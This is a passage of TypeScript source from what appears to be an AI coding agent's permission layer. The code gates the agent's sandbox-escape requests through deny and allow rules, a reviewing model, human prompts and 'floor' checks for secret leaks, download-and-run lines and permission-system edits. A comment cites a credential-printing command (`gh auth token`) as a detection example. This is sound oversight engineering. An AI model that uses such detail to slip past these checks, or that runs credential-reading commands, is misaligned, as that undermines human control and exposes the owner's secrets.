          finding.secret ??= path;
          break;
        }
      }
    }
    if (scan.env.length) finding.secret ??= scan.env[0] === "the environment" ? "the environment" : `$${scan.env[0]}`;
    // A permission-system file the code names, in code that writes files (code.ts `write` names): the floor (round 5 step 2).
    if (scan.writes) {
      for (const path of scan.paths) {
        if (!/[/.~]/.test(path)) continue;
        const classification = this.classify(resolveText(path, this.home), at);
        const system = this.paths.isPermissionSystem(classification.path);
        if (system !== undefined) {
          finding.floor ??= { tier: "danger", kind: `changes the permission system itself (${path}, in ${language} code)`, key: "permission-system", floor: true };
          break;
        }
      }
    }
    for (const line of scan.commands.slice(0, MAX_CODE_COMMANDS)) {
      nested(line);
      // A command the code runs that prints a stored credential (iteration 4: `subprocess.check_output(['gh','auth','token'])`)
      // is a secret source for the code's own sink, as on a shell line (one SECRET_SOURCES table).
      const words = line.split(/\s+/).filter(Boolean).map((word) => word.replace(/^['"]|['"]$/g, ""));
      const source = words.length ? credentialSource(viewOf(words)) : undefined;
      if (source && source !== "the environment") finding.secret ??= source;
    }
    return finding;
  }

  /** Canonical paths this chat's file tools wrote, and its bash lines' redirections (this process); `taskWrote` reads the transcript too. */
  private readonly written = new Set<string>();

  /** The chat's own transcript, for what its tools wrote before this process (the extension sets it). */
  transcript?: () => readonly Entry[];

  /** Record a path this chat's write or edit tool wrote. */
  noteWritten(path: string): void {
    this.written.add(path);
  }

  /**
   * Whether this task wrote a file (round 5, provenance for code it runs): its file tools or bash lines in
   * this process, the ledger (what its commands made), or its transcript's write/edit calls and the bash
   * lines that write it (a restart reads the same transcript).
   */
  taskWrote(path: string): boolean {
    if (this.written.has(path) || this.created.has(path)) return true;
    const entries = this.transcript?.() ?? [];
    // The transcript only grows: a path read against as many entries as before reads the same.
    const cached = this.wroteCache.get(path);
    if (cached && cached.entries === entries.length) return cached.wrote;
    const wrote = this.transcriptWrote(path, entries);
    this.wroteCache.set(path, { entries: entries.length, wrote });
    return wrote;
  }
  private readonly wroteCache = new Map<string, { entries: number; wrote: boolean }>();

  private transcriptWrote(path: string, entries: readonly Entry[]): boolean {
    const name = basename(path);
    for (const entry of entries) {
      const message = (entry as { type?: string; message?: { role?: string; content?: unknown } }).message;
      if ((entry as { type?: string }).type !== "message" || message?.role !== "assistant" || !Array.isArray(message.content)) continue;
      for (const part of message.content as { type?: string; name?: string; arguments?: Record<string, unknown> }[]) {
        if (part?.type !== "toolCall") continue;
        const args = part.arguments ?? {};
        if ((part.name === "write" || part.name === "edit") && typeof args.path === "string" && this.classify(args.path, this.cwd).path === path) return true;
        if (part.name === "bash" && typeof args.command === "string" && args.command.includes(name)) {
          const commands = this.catalogueCommands(args.command, this.cwd) ?? [];
          for (const item of commands) {
            const targets = [...item.writes, ...(item.words[0] === "tee" ? item.words.slice(1) : []), ...(/^(cp|mv|install|ln)$/.test(item.words[0] ?? "") ? item.words.slice(-1) : [])];
            if (targets.some((target) => target !== UNKNOWN && !target.startsWith("-") && (item.cwd !== undefined || isAbsolute(target)) && this.classify(target, item.cwd).path === path)) return true;
          }
        }
      }
    }
    return false;
  }

  /**
   * What the rules say about a bash call, before it runs. Every command the
   * line can run is checked, in `$(…)` and loops too, inert builtins and
   * filters skipped: a `deny` that matches anywhere refuses the line; it
   * runs outside only if every command is an inspection (risk.ts R0) or
   * matches an `allow` whose program is trusted and that may vouch for it
   * (never a dangerous command, unless the user acknowledged it or a task
   * grant covers that danger), none could turn out to match a `deny` or
   * `ask`, and its redirections reach only files the sandbox allows.
   */
  checkCommand(command: string, cwd: string, options: { escalated?: boolean; line?: LineAssessment } = {}): CommandCheck {
    if (!this.enforcing) return { kind: "sandbox" };
    this.refresh();
    const line = options.line ?? this.assess(command, cwd);
    return this.checkCommandLine(line, options);
  }

  private checkCommandLine(line: LineAssessment, options: { escalated?: boolean } = {}): CommandCheck {
    // A line the parser cannot read cannot match a rule: it runs in the
    // sandbox unless it is approved as written.
    if (line.parsed.kind === "opaque") return { kind: "sandbox", tier: line.tier, why: line.kind };
    const rules = this.commandRules();
    const commands = line.commands;
    const used: CommandRule[] = [];
    let outside = commands.some((item) => !item.inert);
    let inspected = false;
    /** An inspection here needs to leave the sandbox, or the agent asked to. */
    let needed = options.escalated === true;
    // No rule vouches for a line that downloads and runs code, or for one on the floor (round 5: a floor the line's code reaches too).
    const lineDanger = line.key === "download-run" || line.floor === true;
    for (const [index, item] of commands.entries()) {
      if (this.redirectProblem(item)) outside = false;
      if (item.inert) continue;
      const deny = rules.find((rule) => rule.decision === "deny" && matchesQuietly(rule.match, item.words));
      if (deny) return { kind: "deny", reason: `Permission denied: \`${describePattern(deny.match)}\` is set to never run.` };
      if (ruleCannotVouch(item.words) || rules.some((rule) => rule.decision !== "allow" && matchesQuietly(rule.match, item.words, true))) {
        outside = false;
        continue;
      }
      const assessment = line.assessments![index];
      // A rule the user kept runs it outside; an inspection may run there without one.
      const allow = lineDanger ? undefined : this.allowRule(rules, item, assessment);
      if (allow) {
        used.push(allow);
        needed = true;
      } else if (!lineDanger && this.inspection(item, assessment) && !this.writesFiles(item)) {
        inspected = true;
        needed ||= assessment.outside === true;
      } else outside = false;
    }
    // A read-only subagent: a command rule does not take a command out of the sandbox (inspections still may).
    if (this.access && !ACCESS_CAPS[this.access].outsideByRule && used.length > 0) outside = false;
    // Inspections the sandbox runs as well stay in it: nothing to leave for.
    if (outside && needed) return { kind: "outside", rules: used, inspected, tier: line.tier, why: line.kind };
    return { kind: "sandbox", tier: line.tier, why: line.kind };
  }

  /**
   * The agent asks to run a bash call outside the sandbox. The floor
   * (floor.ts) goes to a human; everything else to the reviewing model
   * first (round 3), with the code's evidence:
   *
   * - dangerous: its approval runs the line once, never remembered; when it
   *   asks with a listed concern, a human decides: run once, or allow its
   *   patterns until the user's next message;
   * - local: its approval is remembered for the chat; when it asks, a human
   *   decides: once, or always in this project by patterns for similar
   *   commands (the agent's, then each other command's category).
   *
   * `onceOnly` says why no pattern could be offered.
   */
  async requestEscalation(
    command: string,
    proposal: EscalationProposal,
    ctx: RequestContext,
    options: { line?: LineAssessment } = {},
  ): Promise<EscalationOutcome> {
    const started = Date.now();
    this.refresh();
    const mode = approvalModeFor(this.config, "escalate");
    const line = options.line ?? this.assess(command, ctx.cwd);
    const audit: AuditRecord = { tool: "bash", command, capability: "escalate", decision: "deny", decidedBy: "policy", tier: line.tier, kind: line.kind };
    const finish = (record: Partial<AuditRecord>) => this.audit.write({ ...audit, latencyMs: Date.now() - started, ...record } as AuditRecord);
    if (mode === "deny") {
      const reason = this.access
        ? `Permission denied: this command may not run outside the sandbox — ${ACCESS_CAPS[this.access].reason}.`
        : "Permission denied: running commands outside the sandbox is set to always deny.";
      finish({ reason });
      return { ok: false, reason };
    }
    const check = this.checkCommandLine(line, { escalated: true });
    if (check.kind === "deny") {
      finish({ decidedBy: "rule", reason: check.reason, prompted: false });
      return { ok: false, reason: check.reason };
    }
    // A rule or an inspection allows it without review, unless a denial or the floor holds it (round 6, W1).
    const heldOutside = check.kind === "outside" ? await this.gateLine("bash:outside", command, ctx.cwd, line) : undefined;
    if (check.kind === "outside" && !heldOutside) {
      finish({ decision: "allow", decidedBy: check.rules.length ? "rule" : "inspect", prompted: false });
      return { ok: true, scope: "rule", by: "rule" };
    }
    const dangerous = line.tier === "danger";
    // Patterns, each with the pin for a program in a writable place.
    const patterns: Offered[] = [];
    const pinned = (program: string, cwd: string | undefined): { sha256?: string } | undefined => {
      const resolved = this.resolveIn(program, cwd);
      if (!resolved) return undefined;
      return { sha256: this.writableRoots().some((root) => isUnder(resolved, root)) ? fileSha256(resolved) : undefined };
    };
    /** Why only this run can be approved. */
    let onceOnly: string | undefined;
    if (line.parsed.kind === "opaque") {
      onceOnly = `it uses ${line.parsed.reason}, which rules can't check`;
    } else {
      const commands = line.commands;
      const facts = this.riskFacts();
      // Inspections and filters need no rule; nor does a command already allowed.
      const pending = commands
        .map((item, index) => ({ item, assessment: line.assessments![index] }))
        .filter(({ item, assessment }) => !item.inert && !this.inspection(item, assessment));
      for (const pattern of proposal.patterns ?? []) {
        const error = patternError(pattern);
        if (error) return { ok: false, reason: `Invalid pattern ${JSON.stringify(pattern)}: ${error}` };
        // A filter needs no pattern, but the agent may still propose one for it.
        const matched = commands.find((item) => patternMatches(pattern, item.words));
        if (!matched) return { ok: false, reason: `The pattern \`${describePattern(pattern)}\` does not match this command; propose patterns that cover it.` };
        const pin = pinned(matched.words[0], matched.cwd);
        if (!pin) return { ok: false, reason: `\`${matched.words[0]}\` was not found.` };
        patterns.push({ match: pattern, ...pin, env: [...matched.env], dangers: [], proposed: true });
      }
      const rules = this.commandRules();
      onceOnly = commands.map((item) => this.redirectProblem(item)).find(Boolean);
      for (const { item, assessment } of pending) {
        if (onceOnly) break;
        onceOnly = ruleCannotVouch(item.words);
        const held = rules.find((rule) => rule.decision !== "allow" && matchesQuietly(rule.match, item.words, true));
        if (held) onceOnly ??= held.decision === "deny" ? `it could turn out to be \`${describePattern(held.match)}\`, which is set to never run` : `\`${describePattern(held.match)}\` is set to always ask`;
        if (onceOnly) break;
        if (line.key === "download-run") {
          onceOnly = "it downloads code and runs it";
          break;
        }
        const danger = assessment.tier === "danger" ? assessment.key : undefined;
        // Covered: by a proposal, or already allowed.
        const proposed = patterns.find((pattern) => patternMatches(pattern.match, item.words));
        if (proposed) {
          for (const name of item.env) if (!proposed.env.includes(name)) proposed.env.push(name);
          if (danger && !proposed.dangers.includes(danger)) proposed.dangers.push(danger);
          continue;
        }
        if (this.allowRule(rules, item, assessment)) continue;
        const category = categoryPattern(item.words);
        if (typeof category === "string" || patternError(category)) {
          onceOnly = typeof category === "string" ? category : patternError(category)!.replace(/\.$/, "");
          break;
        }
        const pin = pinned(item.words[0], item.cwd);
        if (!pin) {
          onceOnly = `\`${basename(item.words[0])}\` was not found`;
          break;
        }
        const same = patterns.find((pattern) => JSON.stringify(pattern.match) === JSON.stringify(category));
        if (same) {
          for (const name of item.env) if (!same.env.includes(name)) same.env.push(name);
          if (danger && !same.dangers.includes(danger)) same.dangers.push(danger);
        } else patterns.push({ match: category, ...pin, env: [...item.env], dangers: danger ? [danger] : [] });
      }
      void facts;
    }
    if (onceOnly) patterns.length = 0;
    const label = proposal.label?.trim() || undefined;
    const offered = patterns.map((pattern) => describePattern(pattern.match));
    if (onceOnly) audit.onceOnly = onceOnly;
    if (offered.length) audit.offered = offered;

    return this.serialized(async () => {
      // An earlier dialog in the queue may have allowed it meanwhile.
      const beforeStamp = this.configStamp;
      this.refresh();
      const currentLine = this.configStamp === beforeStamp ? line : this.assess(command, ctx.cwd);
      if (!heldOutside && this.checkCommandLine(currentLine, { escalated: true }).kind === "outside" && !(await this.gateLine("bash:outside", command, ctx.cwd, currentLine))) {
        finish({ decision: "allow", decidedBy: "rule", prompted: false });
        return { ok: true, scope: "rule", by: "rule" } as const;
      }
      // The reviewing model decides (round 3). Only the floor (floor.ts) asks without it: a secret leaving
      // the machine, a change to the permission system, the owner's own rule set to ask; and, after it, no
      // judge that could decide. Everything else reaches it, dangers and lines whose target can't be read
      // included, with what the code checked as evidence (`evidenceFor`): the owner's words against the
      // line's targets, the grade, the installed app's data, the ledger. Its approval runs the line (a
      // danger once, never remembered); an ask stands only with a concern from the closed list that the
      // owner's own words don't answer (`answered`).
      // What the line acts on, read once: for the judge, the owner's denials and other tasks' work.
      const read = dangerous && line.parsed.kind !== "opaque" ? this.lineTargets(line) : undefined;
      // The owner's own Deny of a request like it (denials.ts), and another chat's or task's work it touches.
      // Read when there is a denial to check it against, or one to record (its targets may ask git and the catalogue).
      let classOfLine: ActionClass | undefined;
      const actionClass = () => (classOfLine ??= this.lineClass(line, command, ctx.cwd, read));
      const denied = this.denials.any() ? await this.deniedLike(actionClass()) : { similar: [] };
      // Another task's work: a danger's read targets, and what any line destroys of another chat's, globs too (round 6, W3).
      // Another chat's file or folder inside this chat's working tree, lineage unknown: the judge's, with it as evidence (round 6 narrowing).
      const named = read ? await this.foreignTargets("targets" in read ? read.targets : (read.known ?? [])) : undefined;
      const destroyed = named === undefined && this.othersMade().length ? await this.otherTaskOf(actionClass()) : undefined;
      const foreign = named ?? destroyed?.floor;
      const otherReview = foreign === undefined ? destroyed?.review : undefined;
      this.gated?.push({ entry: "bash:escalate", ...(denied.active ? { held: "owner-denied" } : foreign ? { held: "other-task" } : otherReview ? { held: "other-task-review" } : {}) });
      const floor = this.alwaysAsk(line, {
        ...(denied.active ? { ownerDenied: `you denied \`${denied.active.denial.what}\` (${denied.active.denial.at.slice(0, 16).replace("T", " ")} UTC) and haven't asked for it since` } : {}),
        ...(foreign ? { otherTask: foreign } : {}),
      });
      const targets: LineTargets | undefined =
        dangerous && floor === undefined
          ? line.parsed.kind === "opaque"
            ? { unknown: `it uses ${line.parsed.reason}, which Cypher can't read`, known: [] }
            : read
          : undefined;
      // What the line says, as written and with the evaluator's known expansions: an unreadable target the model claims must occur in it.
      if (targets && "unknown" in targets) targets.text = [command, ...line.commands.map((item) => item.words.filter((word) => word !== UNKNOWN).join(" "))].join("\n");
      const unknownTarget = targets && "unknown" in targets ? targets.unknown : undefined;
      // The installed app's data the line reads (risk.ts `concern`): whether the owner's words name it is evidence too.
      const data = [line, ...(line.assessments ?? [])].flatMap((assessment) => (assessment.concern === "installed-app" && assessment.data ? [assessment.data] : []));
      const installedRead = !dangerous && data.length > 0;
      if (floor !== undefined) audit.explicit = { ok: false, reason: `only you can approve this: ${floor.detail}`, targets: [], passed: [] };
      let review: string | undefined;
      /** How the review went, for the permission card. */
      let reviewedCard: CardFacts["review"];
      if (mode === "assisted" && floor === undefined) {
        // The owner's words as they have written them by now: the evidence is checked against them.
        if (dangerous || installedRead) await this.refreshOwnerWords();
        const purpose = [proposal.label && `Purpose: ${proposal.label}`, proposal.reason && `Reason: ${proposal.reason}`].filter(Boolean).join("\n");
        // An approval is remembered for the commands' own categories, never for patterns the agent proposed; a danger's, never.
        // Nor one of another chat's work held for review: the next such line is reviewed again.
        const memo = dangerous || otherReview ? [] : patterns.filter((pattern) => !pattern.proposed);
        const found = this.evidenceFor(targets, data, ctx, denied.similar, [line.kind, ...(line.assessments ?? []).map((assessment) => assessment.kind)], line);
        const evidence: JudgeEvidence | undefined = otherReview ? { ...found, otherChats: [otherReview] } : found;
        const reviewed = await this.review(
          {
            capability: "escalate",
            paths: [],
            zone: "outside the sandbox",
            command,
            tool: "bash",
            justification: purpose || undefined,
            tier: line.tier,
            tierReason: line.kind,
            remembers: memo.map((pattern) => describePattern(pattern.match)),
            ...(targets && "targets" in targets ? { targets: targets.targets.map((target) => describeTarget(target)) } : {}),
            ...(targets && "unknown" in targets ? { targets: (targets.known ?? []).map((target) => describeTarget(target)), unknownTarget: targets.unknown } : {}),
            created: this.createdSummary(line),
            evidence,
          },
          ctx,
        );
        audit.judge = reviewed.state;
        Object.assign(audit, reviewed.audit);
        // No reviewing model could decide: the floor's last row.
        const noJudge = floorOf({ review: reviewed }, "after");
        const verdict = noJudge ? reviewed : this.answered(reviewed, evidence);
        audit.judge = verdict.state;
        // The code's check of what the model cited, for the audit: it no longer gates (round 3).
        if (!noJudge && dangerous && targets && (verdict.decision === "approve" || verdict.claim)) audit.explicit = checkExplicit(verdict.claim ?? {}, targets, this.ownerWords, ctx.branch(), this.explicitFacts());
        else if (!noJudge && installedRead && verdict.decision === "approve") {
          const cited = this.installedConsent(verdict.claim, data);
          audit.explicit = cited.ok ? { ok: true, quote: cited.quote, targets: [], passed: ["quote", "current"] } : { ok: false, reason: cited.reason, targets: [], passed: [] };
        }
        if (verdict.decision === "approve") {
          // `approve-once`: this call runs, and nothing is remembered; so does an approval of a danger, of a
          // line that reads a secret (risk.ts `once`) or the installed app's data, or of an ask the owner's words answered.
          // A line that runs a project script (final pass): its approval was of the script's lines as they are now; a
          // remembered pattern would cover them after any edit. Once.
          // Iteration 3: nor a line Cypher couldn't read in full (a word, a program or a redirection known only when it
          // runs, opaque code, a path whose start is unknown): what was approved isn't what a pattern would match later.
          const unreadable = Boolean(line.opaqueCode?.length || line.unresolved?.length || line.commands.some((item) => item.words.includes(UNKNOWN) || item.reads.includes(UNKNOWN) || item.writes.includes(UNKNOWN)));
          const kept = verdict.once || dangerous || installedRead || unreadable || line.once === true || line.scripts?.length || line.unread?.length || line.assessments?.some((assessment) => assessment.once === true) ? [] : memo;
          for (const pattern of kept) this.addCommandGrant(pattern, "chat", "judge", label);
          const quoted = audit.explicit?.ok && audit.explicit.quote ? ` (your words: "${audit.explicit.quote}")` : "";
          finish({ decision: "allow", decidedBy: "judge", reason: `${verdict.reason}${quoted}`, scope: kept.length ? "chat" : "once", prompted: false });
          return { ok: true, scope: "once", by: "judge", ...(onceOnly ? { onceOnly } : {}) } as const;
        }
        review = verdict.reason;
        audit.reviewer = review;
        reviewedCard = { state: verdict.state, ...(verdict.concern ? { concern: verdict.concern } : {}), ...(verdict.cause ? { cause: verdict.cause } : {}), note: verdict.reason };
      }
      if (!ctx.hasUI) {
        const reason = "Permission denied: running outside the sandbox needs approval and no one is here to approve it.";
        finish({ reason, prompted: false });
        return { ok: false, reason } as const;
      }
      const lines: string[] = [];
      if (dangerous && line.kind) {
        const asks = floor !== undefined ? " This always asks." : unknownTarget ? ` Cypher can't read all it acts on: ${unknownTarget}.` : "";
        lines.push(fact("Note", `Dangerous: it ${homeRelative(line.kind, this.home)}.${asks}`));
      }
      if (!dangerous && floor !== undefined) lines.push(fact("Note", `This always asks: ${homeRelative(floor.detail, this.home)}.`));
      if (proposal.label) lines.push(fact("Purpose", proposal.label));
      lines.push(fact("Command", command));
      for (const pattern of patterns) lines.push(fact("Pattern", describePattern(pattern.match)));
      if (proposal.reason) lines.push(fact("Reason", proposal.reason));
      if (review) lines.push(fact("Review", review.startsWith("Automatic review is paused") ? review : `The reviewing model couldn't approve this automatically. ${review}`));
      lines.push("Note: It runs as you, with your files, keys, keychain and network.");
      if (patterns.some((pattern) => pattern.sha256)) lines.push("Note: A program here is in a writable place; approval covers its current contents only.");
      if (onceOnly) lines.push(fact("Note", `${onceOnly[0].toUpperCase()}${onceOnly.slice(1)}, so it can only run once as written.`));
      if (!onceOnly && dangerous) lines.push("Note: Allow for this task covers commands like it, with the same danger, until your next message.");
      const question = dangerous ? "Run this dangerous command outside the sandbox?" : "Run this command outside the sandbox?";
      const projectOption = `${ALWAYS_IN}${this.projectName}`;
      const options = patterns.length === 0 ? [RUN_ONCE, HUMAN.deny, HUMAN.stop] : dangerous ? [TASK, HUMAN.deny, HUMAN.stop] : [projectOption, ONCE, HUMAN.deny, HUMAN.stop];
      // The owner's "Ask me" for running outside: their rule, though no floor row read it before (no review ran).
      const heldBy: FloorHit | undefined = floor ?? (mode === "ask" ? { id: "owner-rule", reason: "your own setting says to ask", detail: "running commands outside the sandbox is set to Ask me" } : undefined);
      const card = await this.lineCard(command, ctx.cwd, line, read, { floor: heldBy, review: reviewedCard, purpose: proposal.label, reason: proposal.reason, onceOnly, lasting: this.keptOption(options, offered) }, ctx);
      const title = `${question}\n\nContext:\n${lines.join("\n")}${promptLine("escalate", ctx.toolCallId, card)}`;
      const shown = Date.now();
      const choice = await ctx.ui.select(title, options, { signal: ctx.signal, timeout: this.config.ask.timeoutMs ?? undefined });
      const nobody = unanswered(choice, shown, this.config.ask.timeoutMs, ctx.signal);
      const asked = { prompted: true, choice: nobody ?? choice, decidedBy: "user" as const };
      switch (choice) {
        case RUN_ONCE:
        case ONCE:
          finish({ decision: "allow", scope: "once", ...asked });
          return { ok: true, scope: "once", by: "user", ...(onceOnly ? { onceOnly } : {}) } as const;
        case TASK:
          for (const pattern of patterns) this.addCommandGrant(pattern, "task", "user", label);
          finish({ decision: "allow", scope: "task", ...asked });
          return { ok: true, scope: "task", by: "user" } as const;
        case projectOption:
          for (const pattern of patterns) {
            const rule: CommandRule = {
              match: pattern.match,
              decision: "allow",
              ...(patterns.length === 1 && label ? { label } : {}),
              ...(pattern.sha256 ? { sha256: pattern.sha256 } : {}),
              ...(pattern.env.length ? { env: [...pattern.env].sort() } : {}),
              project: this.project,
              createdAt: new Date().toISOString(),
            };
            appendCommandRule(this.agentDir, rule);
            this.config.commands.push(rule);
          }
          this.configStamp = this.readStamp();
          finish({ decision: "allow", scope: "project", ...asked });
          return { ok: true, scope: "project", by: "user" } as const;
        case HUMAN.stop:
          this.denials.record(forRecord(actionClass()), command, this.ownerWords);
          finish({ decision: "abort", ...asked });
          ctx.abort?.();
          return { ok: false, reason: "The user denied this and stopped the turn.", abort: true } as const;
        case HUMAN.deny: {
          this.denials.record(forRecord(actionClass()), command, this.ownerWords);
          const reason = "The user denied running this outside the sandbox.";
          finish({ ...asked, reason });
          return { ok: false, reason: `${reason} Continue in the sandbox or ask the user.` } as const;
        }
        default:
          // Closed, timed out, or an answer that is none of the buttons: no decision, and no denial.
          finish({ ...asked, decision: "dismissed", reason: `No answer (${nobody ?? "not one of the options"}).` });
          return { ok: false, reason: UNANSWERED } as const;
      }
    });
  }

  /**
   * Whether the model cited owner words that ask for reading the installed app's data (explicit.ts
   * `checkDataConsent`): a consent of a kind, its quote in that owner word, naming the data or the
   * app, not taken back or moved on from. The quote is the model's; that it holds is the code's.
   */
  installedConsent(claim: ExplicitClaim | undefined, data: readonly string[]): { ok: true; quote: string } | { ok: false; reason: string } {
    return checkDataConsent(claim, this.ownerWords, data);
  }

  /** Ask the engine for the owner's words as of now; a failure keeps the ones at hand. */
  private async refreshOwnerWords(): Promise<void> {
    if (!this.ownerWordsNow) return;
    try {
      const words = await this.ownerWordsNow();
      if (words) this.ownerWords = words;
    } catch {
      // The words the run started with stand.
    }
  }

  /**
   * The floor (floor.ts `FLOOR`, the rows tested before the judge): why no
   * rule, grant or reviewing model may approve this line, whatever the
   * owner wrote — a secret or credential leaving this machine, a change to
   * the permission system itself (risk.ts sets `floor` on both), or the
   * owner's own command rule set to ask or deny. The last row, no reviewing
   * model, is tested on the review's outcome (`requestEscalation`).
   */
  private alwaysAsk(line: LineAssessment, extra: { ownerDenied?: string; otherTask?: string } = {}): FloorHit | undefined {
    const rules = this.commandRules();
    let ownerRule: string | undefined;
    for (const item of line.commands) {
      if (item.inert) continue;
      const held = rules.find((rule) => rule.decision !== "allow" && matchesQuietly(rule.match, item.words, true));
      if (held) {
        ownerRule = `\`${describePattern(held.match)}\` is set to ${held.decision === "deny" ? "never run" : "always ask"}`;
        break;
      }
    }
    return floorOf({ assessments: [line, ...(line.assessments ?? [])], ownerRule, ...extra }, "before");
  }

  /**
   * What the code established about a line, for the judge (round 3): each owner word checked as a
   * consent for the line's targets (the same checks a cited consent gets: explicit.ts `scanConsents`),
   * the grade of what it does (grades.ts), what its flags add, and whether the owner's words name the
   * installed app's data it reads. Evidence, never a gate.
   */
  private evidenceFor(targets: LineTargets | undefined, data: readonly string[], ctx: RequestContext, denied: readonly DenialRecord[] = [], kinds: readonly (string | undefined)[] = [], line?: LineAssessment): JudgeEvidence | undefined {
    const evidence: { -readonly [K in keyof JudgeEvidence]: JudgeEvidence[K] } = {};
    // Code it runs that can't be read, and paths known only when it runs that could be the permission system (round 5).
    if (line?.opaqueCode?.length) evidence.opaqueCode = line.opaqueCode;
    // The project scripts it runs, their lines as read (final pass), and what the code couldn't read.
    if (line?.scripts?.length) evidence.projectScripts = line.scripts.map((script) => `\`${script.by}\` runs: ${script.lines.slice(0, 12).map((text) => text.slice(0, 160)).join(" ; ")}${script.lines.length > 12 ? " ; …" : ""}`);
    if (line?.unread?.length) evidence.unread = line.unread;
    if (line?.unresolved?.length) evidence.unresolved = line.unresolved;
    if (targets) {
      const known = "targets" in targets ? targets.targets : (targets.known ?? []);
      evidence.consents = scanConsents(targets, this.ownerWords, ctx.branch(), this.memoFacts());
      const grades = gradesOf(known, targets.attributes ?? []).map(describeGrade);
      if (grades.length) evidence.grades = grades;
      if (targets.attributes?.length) evidence.attributes = targets.attributes.map((attribute) => describeAttribute(attribute));
    }
    // What the classifier says a command does, where its targets don't tell the reach (an install's directory).
    const byKind = kindGrades(kinds).map(describeGrade).filter((grade) => !evidence.grades?.includes(grade));
    if (byKind.length) evidence.grades = [...(evidence.grades ?? []), ...byKind];
    if (data.length) evidence.installedData = { paths: [...new Set(data.map((path) => displayPath(path, this.home)))], finding: scanDataConsent(this.ownerWords, data) };
    if (denied.length) evidence.denials = denied.map((denial) => describeDenial(denial));
    if (targets) {
      const notOurs = this.notThisTask("targets" in targets ? targets.targets : (targets.known ?? []));
      if (notOurs.length) evidence.notThisTask = notOurs.map((item) => `${item.what}: ${item.why}${item.named ? ` (the owner's words name it: "${item.named.length > 100 ? `${item.named.slice(0, 100)}…` : item.named}")` : ""}`);
      // Final pass: what it deletes or stops that no ledger on this machine accounts for — not this chat's, not another
      // chat's known one. Who made it is then known to no code here: the judge reads it as unknown, not as this task's.
      const unknown = this.originUnknown("targets" in targets ? targets.targets : (targets.known ?? []), notOurs.map((item) => item.what), line);
      if (unknown.length) evidence.originUnknown = unknown;
    }
    return Object.keys(evidence).length ? evidence : undefined;
  }

  /**
   * A bash line's action class (denials.ts, round 5): one unit per pipeline (effects.ts
   * `commandEffects`, read through wrappers and `find -exec`): its effect classes, and the typed things it
   * acts on — the tool table's entities, git's refs and refspecs (a branch, never a path), the
   * catalogue's targets, the paths its words, redirections and data findings name (canonical, through the
   * resolver: a glob by its fixed directory), the targets read from the line. The line itself when it
   * names nothing.
   */
  private lineClass(given: LineAssessment, command: string, cwd: string, read: LineTargets | undefined): ActionClass {
    // Denials and other tasks' work are read with a program hidden behind an assignment shown (iteration 2).
    const line = given.shown ? { ...given, commands: given.shown } : given;
    const cls = this.lineClassOwn(line, command, cwd, read);
    // What the project scripts it runs do (final pass, scripts.ts): their lines' units, read as lines of their own.
    if (this.scriptDepth >= 2) return cls;
    const extra: ActionClass["units"][number][] = [];
    const written = new Map<string, string | undefined>();
    for (const item of line.commands) {
      const here = item.cwd === undefined ? cwd : this.paths.canonical(item.cwd, this.cwd);
      // A git command that discards a work tree's uncommitted work (iteration 2, `GIT_DISCARDS`) destroys that tree's work:
      // the tree itself is the target, when it isn't this chat's own (its own tree's work is its own to discard).
      const discarded = gitDiscards(unwrapped(item.words));
      if (discarded) {
        const tree = discarded.dir === undefined ? here : discarded.dir === UNKNOWN ? undefined : this.paths.canonical(discarded.dir, here);
        const top = tree === undefined ? undefined : (this.gitRootsOf(tree).top ?? tree);
        if (top !== undefined && !this.inOwnTrees(top)) extra.push({ effects: ["change"], scopes: [{ kind: "path", name: top, says: [displayPath(top, this.home)] }, { kind: "worktree", name: top, says: [displayPath(top, this.home)] }], destroys: true });
      }
      // Inline code's own effects (final pass): the commands it spawns, read as lines of their own, and the processes
      // it signals by pid (code.ts `SIGNAL_CALLS`).
      const inline = codeOf(runWords(item.words), UNKNOWN, undefined);
      const spawned: ProjectScript[] = [];
      // Command lines it may run that the reader didn't read (iteration 3, `operandLines`): their units are its own.
      const lines = this.operandLines([item]);
      if (lines.length) spawned.push({ by: `${basename(unwrapped(item.words)[0] ?? "")} runs`, lines: lines.map((entry) => entry.text), cwd: here });
      if (inline && inline.source.from === "inline" && inline.interpreter.language !== "shell") {
        const language = inline.interpreter.language as Parameters<typeof scanCode>[1];
        const scan = scanCode(inline.source.text, language, secretName);
        if (scan.commands.length) spawned.push({ by: `${basename(item.words[0] ?? "")} code`, lines: scan.commands.slice(0, 16), cwd: here });
        const pids = signaledPids(inline.source.text, language);
        if (pids.length) {
          const scopes = pids.map((pid): DenialScope => ({ kind: "process", name: pid, says: [pid] }));
          extra.push({ effects: ["stop"], scopes, destroys: true });
        }
      }
      // A script this line wrote before running it is read from what it wrote (final pass).
      const scripts = projectScripts(unwrapped(item.words), item.cwd === undefined ? undefined : this.paths.canonical(item.cwd, this.cwd), this.scriptReader(written), (path) => systemLocation(dirname(path)));
      this.noteLineWrite(item, written);
      for (const script of [...spawned, ...scripts]) {
        this.scriptDepth++;
        try {
          for (const text of script.lines) {
            const inner = this.lineClass(this.assess(text, script.cwd), text, script.cwd, undefined);
            for (const unit of inner.units) if (unit.destroys || unit.effects.some((effect) => effect !== "read" && effect !== "run")) extra.push({ ...unit, ...(unit.runtime ? { runtime: unit.runtime.map((operand) => ({ ...operand, by: `${script.by}: ${operand.by}` })) } : {}) });
          }
        } finally {
          this.scriptDepth--;
        }
      }
    }
    return extra.length ? { ...cls, units: [...cls.units, ...extra], scopes: [...cls.scopes, ...extra.flatMap((unit) => unit.scopes.filter((scope) => scope.kind !== "line"))] } : cls;
  }
  private scriptDepth = 0;

  /** Whether a command runs a project script whose lines can destroy something (scripts.ts), for the cheap check of `gateLine`. */
  private runsScript(item: LineCommand): boolean {
    // Inline code that spawns commands or signals a pid (final pass) runs other lines too.
    const inline = codeOf(runWords(item.words), UNKNOWN, undefined);
    if (inline && inline.source.from === "inline" && inline.interpreter.language !== "shell") {
      const language = inline.interpreter.language as Parameters<typeof scanCode>[1];
      if (signaledPids(inline.source.text, language).length || scanCode(inline.source.text, language, secretName).commands.length) return true;
    }
    return projectScripts(unwrapped(item.words), item.cwd === undefined ? undefined : this.paths.canonical(item.cwd, this.cwd), readText, (path) => systemLocation(dirname(path))).length > 0;
  }

  private lineClassOwn(line: LineAssessment, command: string, cwd: string, read: LineTargets | undefined): ActionClass {
    const actions = new Set<string>();
    const all: DenialScope[] = [];
    const units: { effects: EffectClass[]; scopes: DenialScope[]; destroys?: boolean; globs?: string[]; runtime?: RuntimeOperand[] }[] = [];
    const seen = new Set<string>();
    const scopeOf = (scope: DenialScope): DenialScope => {
      const key = `${scope.kind}\u0000${scope.name}\u0000${scope.remote ?? ""}\u0000${scope.scope ?? ""}\u0000${scope.type ?? ""}`;
      if (!seen.has(key)) {
        seen.add(key);
